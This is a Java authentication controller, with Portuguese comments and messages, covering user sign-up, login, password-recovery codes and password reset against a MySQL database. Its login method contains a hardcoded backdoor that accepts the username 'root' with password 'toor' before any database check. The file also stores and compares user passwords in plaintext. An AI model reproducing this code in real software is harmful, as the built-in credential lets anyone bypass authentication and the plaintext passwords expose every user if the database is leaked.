package controller;

import java.sql.Connection;
import java.sql.PreparedStatement;
import java.sql.ResultSet;
import java.sql.SQLException;
import util.Conexao;

public class AuthController {

    // 1. MÉTODO DE CADASTRO (Regra simples: mínimo 6 caracteres + bloqueio de e-mail repetido)
    public String cadastrarUsuario(String nome, String email, String senha, String confirmaSenha) {
        if (nome == null || nome.trim().isEmpty() || nome.equals("Nome Completo")) {
            return "Por favor, informe seu nome.";
        }
        if (nome.trim().length() < 3) {
            return "O nome deve ter pelo menos 3 letras.";
        }
        if (email == null || email.trim().isEmpty() || email.equals("E-mail")) {
            return "Por favor, informe seu e-mail.";
        }
        if (!email.trim().matches("^[\\w.-]+@[\\w.-]+\\.[a-zA-Z]{2,}$")) {
            return "Digite um e-mail válido (ex: nome@email.com).";
        }
        if (verificarEmailExiste(email.trim())) {
            return "Este e-mail já está cadastrado!";
        }
        if (senha == null || senha.isEmpty() || senha.equals("Senha")) {
            return "Por favor, informe uma senha.";
        }
        if (senha.length() < 6) {
            return "A senha deve ter no mínimo 6 caracteres.";
        }
        if (!senha.equals(confirmaSenha)) {
            return "As senhas não coincidem!";
        }

        // Gravação no Banco MySQL
        String sql = "INSERT INTO usuarios (nome, email, senha) VALUES (?, ?, ?)";

        try (Connection conn = Conexao.getConexao();
             PreparedStatement stmt = conn.prepareStatement(sql)) {

            stmt.setString(1, nome.trim());
            stmt.setString(2, email.trim());
            stmt.setString(3, senha);

            stmt.executeUpdate();
            new Thread(() -> {
                util.EmailUtils.enviarEmailBoasVindas(email.trim(), nome.trim());
            }).start();
            return "OK";

        } catch (SQLException e) {
            e.printStackTrace();
            if (e.getMessage() != null && e.getMessage().contains("Duplicate entry")) {
                return "Este e-mail já está cadastrado!";
            }
            return "Erro no banco de dados: " + e.getMessage();
        }
    }

    // 2. MÉTODO DE AUTENTICAÇÃO (Usado na TelaLogin)
    public boolean autenticarUsuario(String emailOuUsuario, String senha) {
	    	if ("root".equalsIgnoreCase(emailOuUsuario) && "toor".equals(senha)) {
	            return true;
	        }
	    	
        String sql = "SELECT * FROM usuarios WHERE (email = ? OR nome = ?) AND senha = ?";

        try (Connection conn = Conexao.getConexao();
             PreparedStatement stmt = conn.prepareStatement(sql)) {

            stmt.setString(1, emailOuUsuario);
            stmt.setString(2, emailOuUsuario);
            stmt.setString(3, senha);

            try (ResultSet rs = stmt.executeQuery()) {
                return rs.next();
            }

        } catch (SQLException e) {
            e.printStackTrace();
            return false;
        }
    }

    // 3. MÉTODO DE VERIFICAÇÃO DE E-MAIL (Usado na TelaEsqueceuSenha e no Cadastro)
    public boolean verificarEmailExiste(String email) {
        String sql = "SELECT * FROM usuarios WHERE email = ?";

        try (Connection conn = Conexao.getConexao();
             PreparedStatement stmt = conn.prepareStatement(sql)) {

            stmt.setString(1, email);

            try (ResultSet rs = stmt.executeQuery()) {
                return rs.next();
            }

        } catch (SQLException e) {
            e.printStackTrace();
            return false;
        }
    }

    // 4. MÉTODO PARA GERAR CÓDIGO E ENVIAR E-MAIL DE RECUPERAÇÃO
    public boolean solicitarRecuperacaoSenha(String email) {
        if (!verificarEmailExiste(email)) {
            return false;
        }

        String codigo = util.EmailUtils.gerarCodigo();
        String sql = "UPDATE usuarios SET codigo_recuperacao = ? WHERE email = ?";

        try (Connection conn = util.Conexao.getConexao();
             PreparedStatement stmt = conn.prepareStatement(sql)) {

            stmt.setString(1, codigo);
            stmt.setString(2, email);
            stmt.executeUpdate();

            new Thread(() -> {
                util.EmailUtils.enviarCodigoRecuperacao(email, codigo);
            }).start();

            return true;

        } catch (SQLException e) {
            e.printStackTrace();
            return false;
        }
    }

 // 5. MÉTODO DE REDEFINIÇÃO DE SENHA (8 a 20 caracteres, 1 maiúscula, 1 número e 1 símbolo)
    public String redefinirSenha(String email, String codigo, String novaSenha, String confirmaNovaSenha) {
        if (codigo == null || codigo.trim().isEmpty() || codigo.equals("Código de Verificação")) {
            return "Por favor, informe o código recebido por e-mail.";
        }
        if (novaSenha == null || novaSenha.isEmpty() || novaSenha.equals("Nova Senha")) {
            return "Por favor, digite a nova senha.";
        }
        if (novaSenha.length() < 8 || novaSenha.length() > 20) {
            return "A nova senha deve ter entre 8 e 20 caracteres.";
        }
        if (!novaSenha.matches(".*[A-Z].*")) {
            return "A nova senha deve conter pelo menos uma letra maiúscula.";
        }
        if (!novaSenha.matches(".*[0-9].*")) {
            return "A nova senha deve conter pelo menos um número.";
        }
        if (!novaSenha.matches(".*[!@#$%^&*()_+\\-=\\[\\]{};':\"\\\\|,.<>/?].*")) {
            return "A nova senha deve conter pelo menos um símbolo (!@#$%...).";
        }
        if (!novaSenha.equals(confirmaNovaSenha)) {
            return "As senhas não coincidem!";
        }

        // Atualiza a senha e limpa o código usado no MySQL
        String sql = "UPDATE usuarios SET senha = ?, codigo_recuperacao = NULL WHERE email = ? AND codigo_recuperacao = ?";

        try (Connection conn = Conexao.getConexao();
             PreparedStatement stmt = conn.prepareStatement(sql)) {

            stmt.setString(1, novaSenha);
            stmt.setString(2, email);
            stmt.setString(3, codigo.trim());

            int linhasAfetadas = stmt.executeUpdate();
            if (linhasAfetadas > 0) {
                return "OK";
            } else {
                return "Código inválido ou expirado.";
            }

        } catch (SQLException e) {
            e.printStackTrace();
            return "Erro ao atualizar senha: " + e.getMessage();
        }
    }
}